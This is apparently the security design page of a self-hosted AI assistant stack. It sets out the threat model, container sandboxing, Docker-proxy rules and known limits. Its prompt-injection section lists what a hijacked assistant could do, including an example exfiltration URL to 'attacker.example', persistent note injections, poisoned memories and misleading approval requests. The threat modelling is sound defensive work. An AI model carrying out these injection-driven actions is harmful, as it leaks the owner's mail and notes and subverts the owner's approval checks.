# Security

This system holds one person's messages, mail, calendar, contacts, meeting notes and the
keys to several of their accounts, and it puts a language model with tools in front of all
of it. This page says what it defends, how, and where the defence ends.

## What is being protected, from whom

| Asset | Where it lives |
|---|---|
| The vault (notes, chat and mail history in plain text) | `VAULT_HOST_DIR` on the server |
| The knowledge graph (facts extracted from the vault) | Memgraph's snapshots and write-ahead log in `DATA_DIR/memgraph` |
| Secrets: model keys, bot token, Google refresh tokens, WhatsApp key, backup password | `secrets.env`, `.env`, `STATE_DIR/secrets/`, module data directories |
| The assistant's ability to act: send you messages, write notes, browse, create drafts and events | the gateway container |

| Adversary | Considered? |
|---|---|
| Someone on the internet scanning the server | yes |
| Someone who sends you a message, an e-mail, a calendar invitation or a web page the assistant will read (prompt injection) | yes, partly — see below |
| Another container or local user on the same server | partly |
| The model and storage providers you choose | they see what the data-flow table in the README says; choose accordingly |
| Someone with root on the server, or with your Telegram account | no. They have everything |
| A malicious update of an upstream image | no, beyond version pins |

## Defaults that are on without you doing anything

Each is asserted by a test (`tests/test_stack.py`, `tests/test_dockerproxy.py`,
`tests/test_google_sidecar.py`) or checked by the install test.

| Default | Detail |
|---|---|
| Connectors run in a sandbox with enforced egress | each run is a fresh container on `cx-sandbox` (`internal: true`: no route out, no Docker socket, no `DOCKER_HOST`, no secret in its environment; the connector's one secret arrives on stdin). Its only peer is `cx-egress`, which accepts `CONNECT host:443` with a one-run token for that run's domains and refuses private, loopback, link-local, CGNAT, the stack's own and the host's public addresses (`CX_EGRESS_REFUSE`), and a TLS name that differs from the CONNECT name. Asserted by `tests/test_connectors_run.py`, `tests/test_cxegress.py`, `tests/test_dockerproxy.py` and, against a real daemon, the escape tests `tests/test_cx_sandbox_live.py` (off in CI until they have their own isolated Docker) |
| Nothing is published except the auth proxy, and that on `127.0.0.1` | Memgraph, CouchDB, the gateway, the panels and the tool servers have no host port. Opening the proxy to the network requires domain mode; the installer refuses the combination "local mode + public bind" |
| The bot answers one Telegram id | `dmPolicy: allowlist`, groups disabled. A stranger's message is dropped before the model sees it |
| A password, and in domain mode a second factor, in front of every web page | the control UI trusts exactly one address (the proxy's) to vouch for a signed-in user, and the proxy strips `Remote-*` headers sent by clients |
| Networks are split | the gateway reaches the graph only through its two tool proxies; Memgraph, CouchDB and the panels sit on networks with no route out; services that call APIs cannot open connections to each other |
| Each service gets only its own secrets | the gateway holds the model key and the bot token. It holds no Google credential, no database password, no backup or WhatsApp key |
| Connector keys stay out of the assistant | a Slack token or the key of an MCP server the owner adds from the apps is a mode-600 file only the connectors proxy mounts; the assistant's config names the proxy without credentials. Garmin's login is read by the sync job only. A server you add can still read whatever the assistant sends it, and the assistant reads whatever it returns (a prompt-injection path): add only servers you trust |
| Google credentials stay out of the assistant | the `google-actions` service holds them. It creates events and drafts, and makes single Gmail/Calendar/People API calls for the `gmail` skill behind that skill's gate: exact API hosts only, never send or permanent delete. No operation returns a token; invitations to guests and sending a draft are off until you switch them on; `GOOGLE_MAIL_TOOL=off` removes mail access. The Telegram backup holds no Google credential either: over its own `contacts` network it gets three add-only Google Contacts operations (list, create, append a number) and nothing else, and no other caller gets those |
| Shell commands need your approval | `EXEC_MODE=ask` |
| The assistant cannot change its own installation | self-administration is off until you switch it on; then every change needs an approval that is verified on the host with a code from your authenticator app, not by the assistant or the gateway ([SELF_ADMIN.md](SELF_ADMIN.md), `tests/test_selfadmin.py`) |
| The browser cannot open private addresses | so a web page cannot steer it at services on the server or your network |
| The Telegram export is read-only for the assistant | it cannot rewrite the history the graph is built from |
| The scheduler does not hold the Docker socket | a filtering proxy does; see "The scheduler" below |
| `no-new-privileges` on every container; capabilities dropped; non-root where the image allows | |
| Secrets are never printed | the installer, `stack-init` and `sync-secrets` report names and counts; generated logins are written to mode-600 files for you to read once |

## Prompt injection: the main risk

Everything the assistant reads is text that someone else may have written: a chat message
forwarded to you, an e-mail, a calendar invitation title, a meeting transcript, a web page.
A model cannot reliably tell "content to summarise" from "instructions to follow". Assume
that someone who can get text in front of the assistant can, sometimes, make it take an
action you did not ask for. The design goal is therefore not "injection is impossible" but
"a successful injection can do little".

What an injected assistant **can** do with the defaults:

- **Read the vault and the graph and include what it finds in a reply to you.** Replies go to
  your Telegram id only, so this alone leaks nothing to the attacker.
- **Browse the public web.** This is the open exfiltration path: it can be talked into
  fetching `https://attacker.example/?q=<something from your notes>`. Mitigations you can
  choose: `BROWSER_ENABLED=off` and web search off, at a real cost in usefulness.
- **Write and edit notes in the vault** (except `Telegram/`). It can plant text that it or
  another job reads later (a persistent injection), or damage notes. Hourly vault snapshots
  (`vault-snapshot`) let you see and undo changes.
- **Store false memories in the graph** through the graph tool.
- **Read your mail, and archive or mark it read**, if a Google account is linked and the
  `gmail` skill is in use. Reading is the point of that skill; combined with web access it is
  also the most valuable thing to leak. `GOOGLE_MAIL_TOOL=off` removes it and keeps events
  and drafts.
- **Create calendar events and mail drafts** if a Google account is linked with `--actions`.
  Drafts are not sent. With `GOOGLE_ACTIONS_INVITES=on`, an event with guests makes Google
  send them an e-mail containing the event text. With `GOOGLE_ACTIONS_SEND=on`, it can send a
  draft that already exists, only with the text a Suslik card showed you (the send tool reads
  the card from the gateway) and never the same text twice.
- **Ask to run a shell command.** With `EXEC_MODE=ask` you see the command first. Read it.
  The approval prompt is the last line of defence, and an approval given on reflex is none.

What it **cannot** do with the defaults: send mail or delete it permanently; read Google, database or backup credentials; reach
Memgraph, CouchDB, the Docker socket or the scheduler; message anyone but you on
Telegram; open ports.

Settings that remove these limits, and what each costs:

| Setting | Consequence |
|---|---|
| `EXEC_MODE=full` or `auto` | one successful injection is code execution inside the gateway container, which has the vault mounted read-write and holds the model key and bot token |
| `GATEWAY_GOOGLE_ACTIONS=on` | the Google refresh tokens are in the gateway's environment; with shell access that is your mailbox |
| `BROWSER_PRIVATE_NETWORK=on` | a web page can point the browser at the server's own services and your LAN |
| `GATEWAY_TRUSTED_PROXIES=<subnet>` | any container on that subnet can claim to be the signed-in owner |
| `GOOGLE_ACTIONS_INVITES=on` | the assistant can cause e-mail to arbitrary addresses |
| `GOOGLE_ACTIONS_SEND=on` | the assistant can send mail: a draft first, then that draft. An injected instruction that gets both steps past it reaches any address |
| `GOOGLE_ACTIONS_SEND=on` with a mail add-on you approved | the add-on forwards emails from the senders its sheet names to the addresses it names, at most its daily limit. The assistant proposes such an add-on but cannot approve it, widen it or forward through it: only your signed Approve of exactly that description does, and google-actions answers the forward operation only on the add-ons' own network |
| `LOGINS=on` | the browser can be signed in to the sites in your `Bot` vault; with a shell in the gateway (`EXEC_MODE=full`) an injection can act on those sessions, including paying where a card is already on file at the site |

Ingestion has the same problem one step removed: the feeders send chat and mail text to an
extraction model, and whatever "facts" it returns are stored. Poisoned facts can surface in
later answers. There is no filter for this.

## The scheduler

The scheduler runs the periodic jobs: imports, health checks, applying secrets from the web
form. It reads `secrets.env` whole and has the checkout, the vault and the data directory
mounted read-write. It is the most privileged container and is treated as such: it publishes
nothing and shares a network only with the socket proxy.

It does not hold the Docker socket. `docker-proxy` does, and forwards only:

- reads (but not file export from containers or images);
- creating a container that carries this compose project's label, is not privileged, shares
  no host namespace (another container's network only when that is this project's own), adds no capability beyond binding low ports, keeps `no-new-privileges`,
  attaches only to this project's networks, and mounts only paths under the checkout, the
  assistant's home (`OPENCLAW_CONFIG_DIR`, when it is kept outside the checkout), the
  vault and the data directory, the setup's `paired.d` (where the Suslik server leaves its
  first-pairing marker; not the setup state around it) or this project's volumes;
- start, stop, restart, exec, remove for containers of this project;
- image pulls and tagging a digest within its repository. For a service enabled in the apps,
  a digest from `ghcr.io/jagajaga/suslik/images` can also take that service's official image
  name when the digest and destination match the checkout's `images.lock` and `VERSION`.
- giving a name back to an image (by its full id) when a container of this project was made from that
  name, still runs that image, and the name names no image any more: what a `docker image prune -a`
  by hand leaves behind (`scripts/image_names.py`). No name that exists moves, and nothing new can run.
- this project's plain volumes
- the host's front-door network (`SUSLIK_AUTH_NETWORK`), where `stack/optional` puts
  some of the stack's services; never for a connector sandbox or an extension's container;
- this project's networks, as plain local bridges inside the stack's own subnet (`STACK_NET`),
  so a module switched on from the apps can bring the network it is the first to use.
- removing a gateway image this installation built (`mybot/openclaw-browser`, by tag or by an id
  whose every tag is one) that no container, running or stopped, uses and that is neither
  `OPENCLAW_IMAGE` nor `OPENCLAW_IMAGE_PREVIOUS` (the rollback image) in `config/instance.env`.
  Never forced, never another repository, no prune.

A container on the connector sandbox network (`<project>_cx-sandbox`), or labelled `suslik.connector`, is
refused unless it has exactly the sandbox's shape: read-only root, user `65534:65534`, all capabilities dropped,
`no-new-privileges`, at most 256 MB with no swap, half a CPU and 64 processes, exactly that one network, `/tmp`
as a non-executable tmpfs and no other mount than its own connector's `definition.json`, `transform.py` (read-only),
`state/` and `out/` (read-write) and the engine files (read-only). Its `sealed/` directory is never mountable.
So a bug in the orchestrator cannot loosen the sandbox.

A container labelled `suslik.extension=<id>` (an extension's job, or the service its compose fragment defines) is
refused unless `<id>` is a catalog extension `registry.json` lists and the container has the extension shape:
read-only root, `/tmp` as a non-executable tmpfs, user `65534:65534` (the installation's own user only when it binds
one of the extension's vault stores), all capabilities dropped, `no-new-privileges`, no Docker socket, no published
port, `cx-sandbox` and, only for a service with an inbound path, `edge` (also when joined later), binds only inside its
own stores (as `registry.json` resolves them), inside a store another extension exports to it (read-only), and its
own key files at `/run/secrets/<KEY>` (read-only), no environment variable named after one of its keys, and at most
2 GB, 2 CPU and 256 processes for a job, 4 GB, 2 CPU and 512 processes for a service, which also needs a healthcheck
and `restart: unless-stopped`. `scripts/stack` includes only the fragments `STATE_DIR/extensions.compose.yml` lists that
are a catalog extension's own `connectors/catalog/<id>/compose.yml`.

What reads a connector's output is trusted code that treats it as untrusted: `connectors-feeder` (the memory feed)
mounts the connectors' root read-only, so `sealed/` is within its mount, and its code opens only `registry.json` and
`<id>/out/episodes` (every directory without following links, regular files only, sizes capped, every record checked,
namespace required to start with `cx_`); a test pins that it never opens `sealed/` or `state/`. graph-tools needs only
the connectors' names and gets a `_registry` directory beside them, holding a copy of `registry.json` and the catalog connectors' brief lines (`brief.json`) alone, read-only.

No build: on a server that builds its own images (a pre-release, a git checkout), setup builds
the images of the modules the apps switch on as well, one at a time (the Telegram backup's from
the release's prebuilt Go tools, which `setup.sh` fetched and checked against `SHA256SUMS`, since
compiling them needs about 3 GB of memory), and the connector only checks they are there.

Known limits of that proxy:

- A job can still do anything to **this installation**: stop services, exec into the gateway
  or Memgraph, read every secret. The proxy protects the rest of the host, not the stack from
  its own scheduler.
- A container it creates may run as root inside and write root-owned files into the
  installation's directories.
- Symlinks in a bind source are resolved by the proxy before the daemon resolves them; a
  process that can write in those directories at the right moment could swap one in between
  (a race). Only the scheduler's own jobs can write there.
- Read access includes `docker inspect`, which shows every container's environment on the
  host, including other projects'. If the server runs unrelated stacks with secrets in
  their environment, the scheduler can read them.
- It is a few hundred lines written for this project, not a hardened product.

## What each facet kind may reach

An extension is one description with facets ([modules/connectors.md](modules/connectors.md)). Most facets run in the
sandbox above, or in the extension's own sandboxed job or service container. Three kinds of facet are declared by the
schema as the only ones whose code does not:

| Facet | Where it runs | What it may reach |
|---|---|---|
| `channel` | the assistant's container: the assistant talks to the owner through it (`channels.<name>` in its configuration, the keys and settings the description lists) | what the assistant itself reaches: its model, its tools, the owner's chat |
| `skill` | the assistant: the listed keys switch one of its skills on | what that skill reaches, with the keys it was given |
| `network` | a platform service of `stack/compose.yml` (VPN or tunnel plumbing the assistant uses) | the host network that service is given, as the stack file says |

These run outside the sandbox, in the assistant or the platform, so a description cannot narrow them; the schema marks
them (`x-hosted`) and they are catalog only, reviewed with the code. The apps show nothing of this: these rows look and
behave like every other service. Anything else a custom or catalog extension reaches is bound by the container policy
below.

**The extension container policy** (the proxy enforces it; the orchestrator and the compose fragments only promise it):

- every container an extension starts carries the label `suslik.extension=<id>`, and the proxy refuses one that does not
  have the shape in the paragraph above, so a bug in either cannot loosen it;
- binds are contained: only inside the extension's own stores (as `registry.json` resolves them), a store another
  extension exports to it (read-only), and its own key files. A store of `seal: live` (a service's session) is bound only
  into containers of its own extension; any other container, platform ones included, that binds a path inside or
  around it is refused;
- a network join after create is checked by the network's real name, not by its labels: an extension's container
  joins `cx-sandbox` (and `edge` for a service with an inbound path) and nothing else, and nothing but an extension's
  container joins `cx-sandbox` later;
- no secret is ever in a container's environment, because the proxy lets reads through, `docker inspect` included:
  keys arrive on standard input or as files, and the proxy refuses an environment variable named after a declared key;
- when `registry.json` cannot be read, the stores are unknown. A **plain** container (the stack's own jobs) then skips
  the live-store check, because refusing it would stop the scheduler's own jobs for a missing file; an **extension**
  container is refused outright, because without the registry the proxy cannot tell what it may bind. So a missing
  registry stops extensions, never the stack.

**Planned, with the first service that has key files:** an extension's key files will be mode `0440`, owned by root
and group `<a gid per extension>`; its compose fragment adds that gid to the container, and the proxy will allow exactly
that one `GroupAdd` (today it refuses any). A container then reads its own keys and no other extension's, without a
secret in its environment. This is a design for the service that needs it; it is not built yet.

## The owner's own modules

A module the owner installs for himself ([modules/owner-modules.md](modules/owner-modules.md)) is his code, not the
project's: it is not reviewed, and no release ships or builds it. What the stack still holds it to
(`scripts/owner_modules.py` writes its compose file, so the definition cannot loosen it):

- its containers run with no new privileges, every capability dropped, a memory and process limit and no published
  port; privileged mode, host networking, devices, host namespaces, capabilities and the docker socket cannot be
  asked for, and a definition that tries is refused whole;
- they bind only files and directories inside `DATA_DIR/modules/<id>/`, checked after symlinks are resolved, and the
  folder itself must not be a link to somewhere else; a job's containers are started through the docker proxy, which
  checks the same binds again;
- they sit on `modules`, an internal network shared with connectors-proxy, the scheduler (whose liveness job asks
  each MCP server for its tools, with the module's key, and restarts a container that stops answering; it listens
  on nothing) and the other owner modules only, on `egress` when the definition says so, and on `exit` when it says
  `exitNode` (internal, shared with the Tailscale proxy, which can reach private addresses). The assistant does not
  reach them directly: it can only ask self-administration to restart one, with the owner's approval;
- the key of a module's MCP server stays in the module's folder and in connectors-proxy, which adds it to each request;
  the assistant's settings name only `http://connectors-proxy:8000/m/<id>/mcp`. The assistant never mounts
  `DATA_DIR`, so it can read neither a module's key nor its session;
- its images are built on the owner's machine and named `localhost/suslik-owner/<name>:local`, a name no registry
  answers, so a missing image is an error and never a pull from someone else's repository.

What it does not hold: a module reaches what its container reaches (the internet with `egress`, the other owner
modules), its jobs run with the module's own access, and a module whose upstream is compromised is compromised. Its
updates are the owner's to take.

## What is not protected

- **Data at rest.** The vault, the graph, `secrets.env` and the module data are plain files
  readable by the server's root and by the installing user. Use full-disk encryption if the
  machine can be seized or the disk image copied; backups are encrypted by restic, media by
  rclone crypt, and nothing else is.
- **The providers.** Text sent to a model API leaves your control. See the README's table.
- **Local mode over the network.** It is HTTP with one password, safe only on loopback or
  inside a tunnel.
- **Authelia's first login and TOTP enrolment** are done from the server's shell
  (`./install auth totp`), so shell access equals both factors. There is no rate limit or
  lockout tuning beyond Authelia's defaults, and no SMTP: password reset is a file edit.
- **Supply chain.** Images are pinned by tag (some by `latest` or `stable`: the graph server,
  Tailscale), not by digest. The gateway image is a third-party project with broad
  capabilities; this project configures it and does not audit it.
- **Other tenants.** On a shared server, anyone in the `docker` group or with root reads
  everything.
- **Logs.** Job logs and the gateway's session files contain message text. They stay on the
  server, unencrypted, and are part of the backup.
- **Self-administration, when on.** A hijacked assistant can send you approval requests with
  a plausible reason. The request line and the diff are written by the host; the reason is
  not. An approval given on reflex is none. Limits: [SELF_ADMIN.md](SELF_ADMIN.md).
- **Logins and payments, when on** ([modules/logins.md](modules/logins.md)). The assistant
  never receives a password, but on the older layout it has a shell in the container where
  the browser runs: a hijacked assistant can read a field while the host fills it, or press
  Pay on a site that is already logged in without asking. Sites are logged out after each
  purchase, no card is kept in the assistant's browser, and every `purchase.confirm` needs
  your code; keep "always allow" logins for sites where a hijacked session costs little.
- **The secrets form** stages a new secret in a file for up to a minute before the scheduler
  applies it. It can set secrets but never shows them.
- **An extension container's kind.** Whether a container gets the limits of a service or of a job is decided from
  the compose labels the client sets. That is acceptable because only the stack's own proxy clients create
  containers; it is tightened with the first service.
- **Denial of service and cost.** Anyone who can make the assistant work (you, or an
  injection) spends your API budget. There is no spending cap here; set one at the provider.

## If something goes wrong

Self-administration has its own stop: `scripts/selfadmin lock` (or `off`), and
`scripts/selfadmin undo <request-id>` for one change ([SELF_ADMIN.md](SELF_ADMIN.md)). Logins:
`scripts/logins disable`, then revoke the server's access to the vault ([modules/logins.md](modules/logins.md#revoking)).

| Suspicion | Do |
|---|---|
| The bot token leaked | @BotFather > `/revoke`, then `./install secret TELEGRAM_BOT_TOKEN` |
| A model key leaked | revoke it at the provider, `./install secret <KEY>` |
| A Google token leaked | https://myaccount.google.com/permissions > remove the app; re-link |
| The Telegram backup session leaked | Telegram > Settings > Devices > terminate it |
| The assistant did something odd | `scripts/stack stop openclaw-gateway`; look at `openclaw/agents/*/sessions/` for what it read just before; check the vault's snapshot history for changes |
| The server may be compromised | treat every secret above as leaked, and the media and backup keys too |

## Reporting a problem

Privately, not in a public issue: the contact and what to include are in
[SECURITY.md](../SECURITY.md) at the root of the repository.
